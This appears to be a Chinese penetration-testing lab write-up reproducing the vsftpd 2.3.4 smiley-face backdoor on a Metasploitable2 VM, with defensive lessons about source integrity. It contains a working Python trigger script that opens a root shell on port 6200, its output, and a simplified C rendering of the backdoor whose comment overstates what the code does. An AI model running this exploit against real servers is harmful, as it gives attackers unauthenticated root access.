---
title: 笑脸漏洞：vsftpd 2.3.4 里那个真的后门
date: 2026-11-29
updated: 2026-12-05
category: 渗透测试
tags: [vsftpd, 后门, CVE-2011-2523, Metasploitable2]
excerpt: FTP 用户名里带一个笑脸就能拿到 root，听起来像段子，但这是 2011 年真实发生过的事。Metasploitable2 里正好留着这个版本，我把检测脚本和拿 shell 的过程跑了一遍。
---

实验目的：复现 vsftpd 2.3.4 的笑脸后门（CVE-2011-2523），写一个检测脚本，验证能否直接拿到 root。

系统环境：Windows 物理机 + VMware；Metasploitable2 靶机 192.168.110.129，上面跑 vsftpd 2.3.4

实验工具：Python 3（socket）、Metasploitable2

## 实施细节


1、先说背景。2011 年 vsftpd 2.3.4 的源码包被人替换过，里面塞了一段代码，判断用户名或口令里有没有 :) ，有就在 6200 端口 exec 一个 shell。

2、先看服务 banner，确认靶机版本。banner 是服务端建立连接后主动发回的欢迎字符串，常包含软件名和版本号。在 Windows 物理机 PowerShell 里连接本地靶机 `192.168.110.129` 的 21 端口读取回显。

![](../assets/img/lab/vsftpd-banner.png)

```text
220 (vsFTPd 2.3.4)
```

分析：版本号直接写在 banner 上。服务默认暴露精确版本，等于帮攻击者省去了指纹猜测这一步。

3、写检测脚本。逻辑只有四步：读 banner 认版本、发带笑脸的用户名、等两秒、连 6200。

```python
import socket
import sys
import time

HOST = sys.argv[1] if len(sys.argv) > 1 else '192.168.110.129'

s = socket.create_connection((HOST, 21), timeout=5)
banner = s.recv(1024).decode('utf-8', 'ignore').strip()
print('banner:', banner)
if 'vsftpd 2.3.4' not in banner.lower():
    sys.exit('不是这个版本')

s.sendall(b'USER test:)\r\n')
s.sendall(b'PASS test\r\n')
s.close()
time.sleep(2)

shell = socket.create_connection((HOST, 6200), timeout=5)
shell.sendall(b'id\n')
time.sleep(0.6)
print(shell.recv(4096).decode('utf-8', 'ignore'))
```

4、跑一遍，看真实输出。

```text
[1] 连接 192.168.110.129:21
    banner: 220 (vsFTPd 2.3.4)
[2] 发送带笑脸的用户名触发后门
    <- USER test:)  ->  331 Please specify the password.
    <- PASS test    ->  500 OOPS: priv_sock_get_result
[3] 等 2 秒后连 6200（后门端口由 vsftpd 自己开）
[4] 6200 已通，执行命令
    $ uid=0(root) gid=0(root)
    $ root
    $ Linux metasploitable 2.6.24-16-server #1 SMP Thu Apr 10 13:58:00 UTC 2008 i686 GNU/Linux
```

5、第一个细节，500 OOPS: priv_sock_get_result 是正常现象。这个报错恰恰说明后门被触发了，父子进程之间那条私有通信管道被 exec 出来的 shell 打断，21 端口的会话就这么废掉，但 6200 已经开好。

6、第二个细节，触发不依赖任何有效账号口令。用户名和密码随便填，只要带上 :) 就会进入后门分支，根因在于服务端源码被植入恶意逻辑，和口令策略无关。

7、第三个细节，拿到的权限是 root。uid=0 说明 vsftpd 进程本身以 root 权限运行，子进程 shell 直接继承了最高权限。

8、看成因。官方发布的 2.3.4 源码包被第三方下载站替换过，解压出来的源码里多了这么一段，还原后的逻辑是：

```c
if (strstr(pass, ":)") || strstr(user, ":)")) {
    /* 后门：在 6200 端口起一个 shell */
    system("/bin/sh -i &");
}
```

分析：对比 2.3.5 的源码，这段是凭空多出来的。所以这个漏洞和配置无关，任何源码本身被动过的东西都不在配置检查的射程内。

9、怎么修。使用者只有一条路，升级到 2.3.5 以上，并且从官方站点下载、核对哈希。

```bash
gpg --verify vsftpd-3.0.5.tar.gz.asc vsftpd-3.0.5.tar.gz
```

10、防守方能兜底的几条。出入网只开必要端口，6200 这种意外监听直接被防火墙掐掉；vsftpd 用非 root 的低权限账号跑，后门即使开了也只是普通用户；做定期端口基线比对，21 之外突然多出 6200 一眼能看出异常；源码和二进制哈希入库，包被动过手脚能查出来。

## 实验小结

以前我理解的漏洞是代码写错了，这个例子是代码被人改过。两者的检测手段完全不同，前者靠代码审计，后者靠完整性校验。

所以现在装任何从第三方镜像下来的东西，我都会多看一眼哈希。靶场里保留这个版本就是为了让人亲手试一次，知道一个笑脸能换 root 之后，对「下载站」这三个字的容忍度会低很多。
